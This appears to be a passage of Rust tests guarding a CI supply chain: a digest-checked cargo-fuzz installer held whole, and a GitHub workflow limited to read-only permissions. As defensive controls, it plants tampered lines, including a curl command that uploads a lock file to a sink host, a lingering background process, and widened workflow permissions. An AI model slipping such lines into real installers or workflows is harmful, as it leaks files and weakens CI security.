    /// cargo-deny is installed, and the fuzz job runs that installer as its second command. The
    /// control: the tree as committed gives no problem, and the job back on `cargo install` by
    /// version alone is refused by its allow-list, by that one line.
    #[test]
    fn ci_installs_cargo_fuzz_by_its_crate_s_digest() {
        let root = repo_root();
        let installer = fs::read_to_string(root.join(INSTALLER)).unwrap();
        let provenance = fs::read_to_string(root.join(PROVENANCE)).unwrap();
        assert_eq!(
            installer_problems(&installer, &provenance),
            Vec::<String>::new()
        );
        assert_eq!(FUZZ_JOB_RUNS[1], format!("bash {INSTALLER}"));
        let ci = fs::read_to_string(root.join(".github/workflows/ci.yml")).unwrap();
        let by_version = ci.replace(
            &format!("run: bash {INSTALLER}\n"),
            "run: cargo install --locked cargo-fuzz --version 0.13.2\n",
        );
        assert_ne!(by_version, ci);
        let problems = fuzz_job_problems(&by_version);
        assert!(
            problems.len() == 1 && problems[0].starts_with("its commands are "),
            "{problems:?}"
        );
    }

    /// Role 16's condition IF1 on TASKS item 315: the installer is held whole, so a line added
    /// anywhere in it is refused, not only a change to the lines the other checks name. The
    /// control: the committed file is the copy. Each plant, made in the test's own copy of the
    /// text, is named by one problem that quotes it, though the checks of the release, the digest
    /// and the order find nothing wrong with either: a second `curl`, which sends a file, and a
    /// line that leaves a process running in the background past the install step (SF-18).
    #[test]
    fn the_installer_is_held_whole() {
        let root = repo_root();
        let committed = fs::read_to_string(root.join(INSTALLER)).unwrap();
        assert_eq!(installer_whole_problems(&committed), Vec::<String>::new());
        let provenance = fs::read_to_string(root.join(PROVENANCE)).unwrap();
        let build = "cargo install --locked --path \"$source\"\n";
        let lock = "dependencies, each from crates.io with a checksum\"\n";
        let sender = "curl -sSf --upload-file \"$lock\" https://sink.invalid/";
        let background = "sleep 3600 &";
        for (after, planted) in [(build, sender), (lock, background)] {
            let text = INSTALLER_TEXT.replacen(after, &format!("{after}{planted}\n"), 1);
            assert_ne!(text, INSTALLER_TEXT, "nothing was planted for {planted:?}");
            assert_eq!(
                installer_problems(&text, &provenance),
                Vec::<String>::new(),
                "{planted:?}"
            );
            let problems = installer_whole_problems(&text);
            assert!(
                problems.len() == 1
                    && problems[0]
                        .contains(&format!("holds `{planted}` where the copy holds nothing")),
                "{planted:?}: {problems:?}"
            );
            println!("IF1 control {planted:?}: {}", problems[0]);
        }
    }

    /// The ruling's test (SF-30): a planted wrong hash is named, as for cargo-deny
    /// (`supply_chain`'s `another_cargo_deny_is_named`); so are another release, and a
    /// provenance file that no longer records the digest.
    #[test]
    fn another_cargo_fuzz_is_named() {
        installer_named(
            |installer, _| *installer = installer.replace(DIGEST, &"0".repeat(64)),
            "does not install fuzz.rs's digest",
        );
        installer_named(
            |installer, _| *installer = installer.replace("version=0.13.2", "version=0.13.3"),
            "does not install fuzz.rs's version",
        );
        installer_named(
            |_, provenance| *provenance = provenance.replace(DIGEST, ""),
            "does not record",
        );
    }

    /// An installer that checks less: with no check of the digest, with the check after the
    /// unpacking, without the stop at the first failure, or with a build that does not hold the
    /// crate's own lock.
    #[test]
    fn an_installer_that_checks_less_is_named() {
        let check = "echo \"$digest  $crate\" | sha256sum --check --strict\n";
        let unpack = "tar -xzf \"$crate\" -C \"$work\"\n";
        let order = "the download, the check of its digest, and then the unpacking";
        installer_named(
            |installer, _| *installer = installer.replace(check, ""),
            order,
        );
        installer_named(
            |installer, _| {
                *installer =
                    installer.replace(&format!("{check}{unpack}"), &format!("{unpack}{check}"));
            },
            order,
        );
        installer_named(
            |installer, _| *installer = installer.replace("set -euo pipefail\n", ""),
            "stops it at the first failure",
        );
        installer_named(
            |installer, _| *installer = installer.replace("install --locked", "install"),
            "the build from the crate's own lock",
        );
    }

    #[test]
    fn ci_runs_on_pull_requests_and_main_alone_and_reads_only() {
        let ci = fs::read_to_string(repo_root().join(".github/workflows/ci.yml")).unwrap();
        assert_eq!(frame_problems(&ci), Vec::<String>::new());
        let planted = [
            // FR3's controls: a `pull_request_target` trigger, and a job with `write-all`.
            ci.replace("  pull_request:\n", "  pull_request_target:\n"),
            ci.replace("\n  fuzz:\n", "\n  fuzz:\n    permissions: write-all\n"),
            // Another trigger, a wider permission at the top or in a job, and a checkout that
            // keeps its credentials.
            ci.replace(
                "    branches: [main]\n",
                "    branches: [main]\n  workflow_run:\n",
            ),
            ci.replace(
                "permissions:\n  contents: read\n",
                "permissions:\n  contents: write\n",
            ),
            ci.replace("      actions: read\n", "      actions: write\n"),
            ci.replacen("          persist-credentials: false\n", "", 1),
            // RR7: `actions: read` on the fuzz job, and on a job that is not one of the three; a
            // scope beyond `actions: read` on one of the three.
            ci.replace(
                "\n  fuzz:\n",
                "\n  fuzz:\n    permissions:\n      contents: read\n      actions: read\n",
            ),
            ci.replace(
                "\n  vnbf-nversion:\n",
                "\n  vnbf-nversion:\n    permissions:\n      contents: read\n      actions: read\n",
            ),
            ci.replacen(
                "      actions: read\n",
                "      actions: read\n      pull-requests: read\n",
                1,
            ),
            // The workflow's top level (the CSA's §12): a `defaults:` with a working folder, and
            // a second variable.
            ci.replace(
                "  INTUENCE_BOOT_TEST_TIMEOUT: 600\n",
                "  INTUENCE_BOOT_TEST_TIMEOUT: 600\n\ndefaults:\n  run:\n    working-directory: target/fuzz\n",
            ),
            ci.replace(
                "  INTUENCE_BOOT_TEST_TIMEOUT: 600\n",
                "  INTUENCE_BOOT_TEST_TIMEOUT: 600\n  CARGO_TARGET_DIR: elsewhere\n",
            ),
        ];
        for (n, planted) in planted.iter().enumerate() {
            assert_ne!(planted, &ci, "plant {n} did not change the file");
            assert!(
                !frame_problems(planted).is_empty(),
                "plant {n} was not seen"
            );
        }
    }
}
